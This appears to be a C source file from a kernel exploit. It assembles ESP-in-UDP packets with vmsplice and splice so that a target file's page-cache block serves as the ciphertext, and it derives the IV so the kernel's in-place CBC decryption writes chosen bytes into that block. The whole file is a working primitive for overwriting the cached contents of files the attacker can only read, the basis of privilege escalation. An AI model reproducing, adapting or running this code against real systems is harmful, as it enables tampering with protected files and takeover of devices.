/*
 * Assemble and send ESP-in-UDP packets with splice/vmsplice. See dfr_splice.h for details.
 */
#include "dfr_splice.h"

#include <errno.h>
#include <string.h>
#include <unistd.h>

#include <fcntl.h>
#include <sys/socket.h>
#include <sys/uio.h>

#include "aes256.h"
#include "dfr_sha256.h"

#define ESP_HDR_LEN 8   /* SPI + Seq */
#define ESP_IV_LEN 16
#define ESP_BLOCK 16    /* One AES block and the rewrite granularity used here. */

static void put_be32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v >> 24);
    p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8);
    p[3] = (uint8_t)v;
}

/*
 * Derive the IV so the kernel's decrypted result equals desired.
 *     plaintext = AES_DEC(key, C_old) XOR IV   （ESP/CBC）
 *     => IV = AES_DEC(key, C_old) XOR desired
 */
static void compute_iv(const uint8_t aes_key[32],
                       const uint8_t old_content[16],
                       const uint8_t desired[16],
                       uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(aes_key, old_content, dec);
    for (int i = 0; i < 16; i++) iv[i] = (uint8_t)(dec[i] ^ desired[i]);
}

int dfr_write_block16(int udp_fd, int file_fd, off_t offset,
                      uint32_t spi, uint32_t seq,
                      const uint8_t aes_key[32],
                      const uint8_t *auth_key, size_t auth_key_len,
                      int icv_len,
                      const uint8_t desired[16]) {
    if (icv_len < 0 || icv_len > 32) return -EINVAL;

    /* 1) Read the current target block: it is both the "ciphertext" and input for the ICV. */
    uint8_t old_content[ESP_BLOCK];
    ssize_t got = pread(file_fd, old_content, sizeof(old_content), offset);
    if (got != (ssize_t)sizeof(old_content)) return -EIO;

    /* 2) Derive the IV. */
    uint8_t iv[ESP_IV_LEN];
    compute_iv(aes_key, old_content, desired, iv);

    /* 3) ESP header: SPI + Seq + IV. */
    uint8_t hdr[ESP_HDR_LEN + ESP_IV_LEN];
    put_be32(hdr, spi);
    put_be32(hdr + 4, seq);
    memcpy(hdr + ESP_HDR_LEN, iv, ESP_IV_LEN);

    /* 4) Truncated ICV = HMAC-SHA256(authentication key, ESP header (8) || IV (16) || ciphertext (16)).
     *    The HMAC input is always 40 bytes, regardless of authsize. authsize only determines
     *    how many bytes are appended to the packet (see calibrate). */
    uint8_t hmac_msg[40];
    memcpy(hmac_msg, hdr, ESP_HDR_LEN);
    memcpy(hmac_msg + ESP_HDR_LEN, iv, ESP_IV_LEN);
    memcpy(hmac_msg + ESP_HDR_LEN + ESP_IV_LEN, old_content, ESP_BLOCK);
    uint8_t mac[32];
    dfr_hmac_sha256(auth_key, auth_key_len, hmac_msg, sizeof(hmac_msg), mac);

    /* 5) Join the three segments with a pipe; the ciphertext segment must use splice
     *    (preserving the page-cache reference). */
    int pfd[2];
    if (pipe(pfd) < 0) return -errno;

    int rc = 0;
    int total = ESP_HDR_LEN + ESP_IV_LEN + ESP_BLOCK + icv_len;

    struct iovec iov1 = {.iov_base = hdr, .iov_len = sizeof(hdr)};
    if (vmsplice(pfd[1], &iov1, 1, 0) != (ssize_t)sizeof(hdr)) {
        rc = -errno;
        goto out;
    }

    {
        off64_t off = (off64_t)offset; /* bionic's splice prototype takes off64_t. */
        if (splice(file_fd, &off, pfd[1], NULL, ESP_BLOCK, SPLICE_F_MOVE) != ESP_BLOCK) {
            rc = -EIO;
            goto out;
        }
    }

    if (icv_len > 0) {
        struct iovec iov3 = {.iov_base = mac, .iov_len = (size_t)icv_len};
        if (vmsplice(pfd[1], &iov3, 1, 0) != icv_len) {
            rc = -errno;
            goto out;
        }
    }

    /* 6) Pipe -> UDP. A single splice sends the complete packet, letting the kernel
     *    construct the skb's fragment list. */
    {
        ssize_t s = splice(pfd[0], NULL, udp_fd, NULL, (size_t)total, 0);
        if (s != total) rc = -EIO;
    }

out:
    close(pfd[0]);
    close(pfd[1]);
    return rc;
}
